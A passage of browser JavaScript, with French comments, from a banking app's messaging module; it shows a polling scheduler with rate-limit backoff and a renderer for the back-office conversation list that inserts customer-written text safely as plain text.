      try { p = tache(); } catch (e) { penalite = Math.min(penalite + 5000, 30000); fin(); return; }
      if (!p || typeof p.then !== "function") { fin(); return; }
      p.then(function (nouveaux) {
        penalite = 0;
        if (nouveaux) dernierEchange = Date.now();
        fin();
      }, function (err) {
        /* 429 = « tu sondes trop vite », pas « la messagerie est cassée ».
           On ralentit en silence : afficher une erreur ici apprendrait au
           client à se méfier d'un écran qui fonctionne. */
        var m = err && err.message ? String(err.message) : "";
        penalite = m.indexOf("429") >= 0 ? Math.min(penalite + 15000, 60000)
                                         : Math.min(penalite + 5000, 30000);
        fin();
      });
    }

    function surVisibilite() {
      if (!actif) return;
      if (document.hidden) {
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
        return;
      }
      /* Retour sur l'onglet : rattrapage IMMÉDIAT. C'est ce qui permet de
         mettre le sondage à zéro en arrière-plan sans que le client trouve un
         fil périmé en revenant. */
      penalite = 0;
      executer();
    }

    document.addEventListener("visibilitychange", surVisibilite);

    return {
      demarrer: function () {
        if (actif) return;
        actif = true;
        dernierEchange = Date.now();
        planifier();
      },
      arreter: function () {
        actif = false;
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
      },
      /** À appeler après un envoi : la conversation est vivante, on accélère. */
      reveiller: function () {
        dernierEchange = Date.now();
        penalite = 0;
        planifier();
      },
      /** Force un tour tout de suite (après un envoi, un changement de fil…). */
      maintenant: function () { if (actif) { if (minuteur) window.clearTimeout(minuteur); executer(); } },
    };
  }

  /* ==========================================================================
     7. LISTE DES CONVERSATIONS (back-office)
     Rendue ici pour la même raison que les bulles : le nom du client et
     l'extrait du dernier message sont des données saisies par un utilisateur.
     ========================================================================== */

  /**
   * @param {HTMLElement} ul       liste .ek-conv-liste, vidée à chaque rendu
   * @param {Array} conversations  telles que servies par l'API
   * @param {Object} options
   *        cleDe(conv)     identifiant de la conversation — côté EKBANKING
   *                        c'est `userId` : le back-office désigne un fil par
   *                        le CLIENT, pas par un second identifiant.
   *        selectionne     valeur de cleDe() de la conversation ouverte
   *        lireNom(conv)   nom affiché du titulaire
   *        surChoix(conv)  ouverture
   *        marqueur(conv)  élément facultatif ajouté en fin de première ligne
   *                        (badge « classée », par exemple)
   */
  function rendreConversations(ul, conversations, options) {
    var opt = options || {};
    vider(ul);

    if (!conversations || !conversations.length) {
      var li0 = document.createElement("li");
      var p = el("p", "empty", opt.texteVide || "Aucune conversation.");
      p.setAttribute("data-aide", "non");
      p.style.padding = "var(--ek-sp-5) var(--ek-sp-4)";
      li0.appendChild(p);
      ul.appendChild(li0);
      return;
    }

    conversations.forEach(function (conv) {
      var nom = (opt.lireNom ? opt.lireNom(conv) : conv.client || conv.nom) || "Client";
      var nonLus = Number(conv.nonLus || conv.unread || conv.unreadCount || 0) || 0;
      /* ⚠️ DÉBUT D'UN MESSAGE ÉCRIT PAR UN CLIENT (`apercu`, cf.
         backend/src/routes/messages.ts) : il descend ici en textContent, comme
         le corps des bulles. Aucun chemin de cette fonction n'écrit de HTML. */
      var extrait = conv.apercu || conv.lastMessagePreview || conv.dernierMessage || conv.extrait || "";
      var quand = conv.dernierMessageAt || conv.lastMessageAt || conv.updatedAt || conv.createdAt || null;
      var cle = opt.cleDe ? opt.cleDe(conv) : conv.id;

      var bouton = el("button", "ek-conv" + (nonLus > 0 ? " ek-conv--nonlu" : ""));
      bouton.type = "button";
      if (opt.selectionne !== null && opt.selectionne !== undefined &&
          String(opt.selectionne) === String(cle)) {
        bouton.setAttribute("aria-current", "true");
      }

      bouton.appendChild(el("span", "ek-conv-avatar", initiales(nom)));

      var corps = el("div", "ek-conv-corps");
      var ligne1 = el("div", "ek-conv-ligne1");
      ligne1.appendChild(el("span", "ek-conv-nom", nom));
      var marque = opt.marqueur ? opt.marqueur(conv) : null;
      if (marque) ligne1.appendChild(marque);
      if (quand) {
        var dateNode = el("span", "ek-conv-date", dateCourte(quand));
        dateNode.title = horodatageComplet(quand);
        ligne1.appendChild(dateNode);
      }
      corps.appendChild(ligne1);

      /* L'extrait vient d'un message écrit par le client : textContent. */
      var ligne2 = el("div", "ek-conv-ligne1");
      ligne2.appendChild(el("p", "ek-conv-extrait", extrait || "Aucun message."));
      if (nonLus > 0) {
        var pastille = el("i", "ek-conv-pastille", nonLus > 99 ? "99+" : String(nonLus));
        pastille.setAttribute("aria-hidden", "true");
        ligne2.appendChild(pastille);
      }
      corps.appendChild(ligne2);
      bouton.appendChild(corps);

      /* Le nom accessible dit tout ce que l'œil lit : qui, combien de non-lus,
         et quand — sans que le lecteur d'écran ait à parcourir trois nœuds. */
      bouton.setAttribute(
        "aria-label",
        nom + (nonLus > 0 ? ", " + nonLus + " message" + (nonLus > 1 ? "s" : "") + " non lu" + (nonLus > 1 ? "s" : "") : "") +
        (quand ? ", dernier message le " + horodatageComplet(quand) : "")
      );

      if (opt.surChoix) {
        bouton.addEventListener("click", function () { opt.surChoix(conv); });
      }

      var li = document.createElement("li");
      li.appendChild(bouton);
      ul.appendChild(li);
    });
  }

  /* ========================================================================== */

  window.EKMessagerie = {
    MAX_CARACTERES: MAX_CARACTERES,
    normaliser: normaliser,
    extraireListe: extraireListe,
    creerFil: creerFil,
    creerSondage: creerSondage,
    creerGardeIdentite: creerGardeIdentite,
    rendreConversations: rendreConversations,
    autoTaille: autoTaille,
    initiales: initiales,
    heure: heure,
    libelleJour: libelleJour,
    dateCourte: dateCourte,
    horodatageComplet: horodatageComplet,
  };
})(window, document);
